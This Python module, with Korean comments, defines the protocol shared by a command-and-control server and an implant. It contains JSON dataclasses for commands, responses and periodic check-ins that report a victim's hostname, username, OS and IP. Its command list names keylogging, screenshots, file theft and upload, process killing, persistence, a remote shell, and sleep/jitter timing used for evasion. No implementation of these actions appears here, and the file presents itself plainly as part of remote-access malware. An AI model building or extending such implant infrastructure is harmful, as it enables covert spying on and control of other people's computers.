"""C2 프로토콜: 명령/응답 스키마 정의. C2 서버와 임플란트가 공용."""
from dataclasses import dataclass, field
from typing import Any, Optional
import json
import time


# ── 명령 (C2 → 임플란트) ──────────────────────────────────────────────

@dataclass
class Command:
    cmd: str
    args: dict = field(default_factory=dict)
    id: int = 0

    def to_json(self) -> str:
        return json.dumps({"cmd": self.cmd, "args": self.args, "id": self.id})

    @classmethod
    def from_json(cls, s: str) -> "Command":
        d = json.loads(s)
        return cls(cmd=d["cmd"], args=d.get("args", {}), id=d.get("id", 0))


# ── 응답 (임플란트 → C2) ──────────────────────────────────────────────

@dataclass
class Response:
    cmd: str
    id: int
    ok: bool
    data: Any = None
    error: str = ""
    ts: float = field(default_factory=time.time)

    def to_json(self) -> str:
        return json.dumps({
            "cmd": self.cmd, "id": self.id, "ok": self.ok,
            "data": self.data, "error": self.error, "ts": self.ts,
        }, ensure_ascii=False)

    @classmethod
    def from_json(cls, s: str) -> "Response":
        d = json.loads(s)
        return cls(
            cmd=d["cmd"], id=d.get("id", 0), ok=d.get("ok", True),
            data=d.get("data"), error=d.get("error", ""),
            ts=d.get("ts", time.time()),
        )


# ── 체크인 (임플란트 → C2, 주기적) ───────────────────────────────────

@dataclass
class Checkin:
    agent_id: str
    hostname: str
    username: str
    os_info: str
    ip: str
    ts: float = field(default_factory=time.time)

    def to_json(self) -> str:
        return json.dumps({
            "agent_id": self.agent_id, "hostname": self.hostname,
            "username": self.username, "os_info": self.os_info,
            "ip": self.ip, "ts": self.ts,
        }, ensure_ascii=False)


# ── 명령 상수 ─────────────────────────────────────────────────────────

CMD_SYSINFO = "sysinfo"
CMD_KEYLOG_START = "keylog_start"
CMD_KEYLOG_STOP = "keylog_stop"
CMD_SCREENSHOT = "screenshot"
CMD_FILE_LIST = "file_list"
CMD_FILE_READ = "file_read"
CMD_FILE_DOWNLOAD = "file_download"
CMD_FILE_UPLOAD = "file_upload"
CMD_PROC_LIST = "proc_list"
CMD_PROC_KILL = "proc_kill"
CMD_PERSIST = "persist"
CMD_UNPERSIST = "unpersist"
CMD_SHELL = "shell"
CMD_SLEEP = "sleep"
CMD_JITTER = "jitter"
CMD_EXIT = "exit"

ALL_COMMANDS = [
    CMD_SYSINFO, CMD_KEYLOG_START, CMD_KEYLOG_STOP, CMD_SCREENSHOT,
    CMD_FILE_LIST, CMD_FILE_READ, CMD_FILE_DOWNLOAD, CMD_FILE_UPLOAD,
    CMD_PROC_LIST, CMD_PROC_KILL, CMD_PERSIST, CMD_UNPERSIST,
    CMD_SHELL, CMD_SLEEP, CMD_JITTER, CMD_EXIT,
]
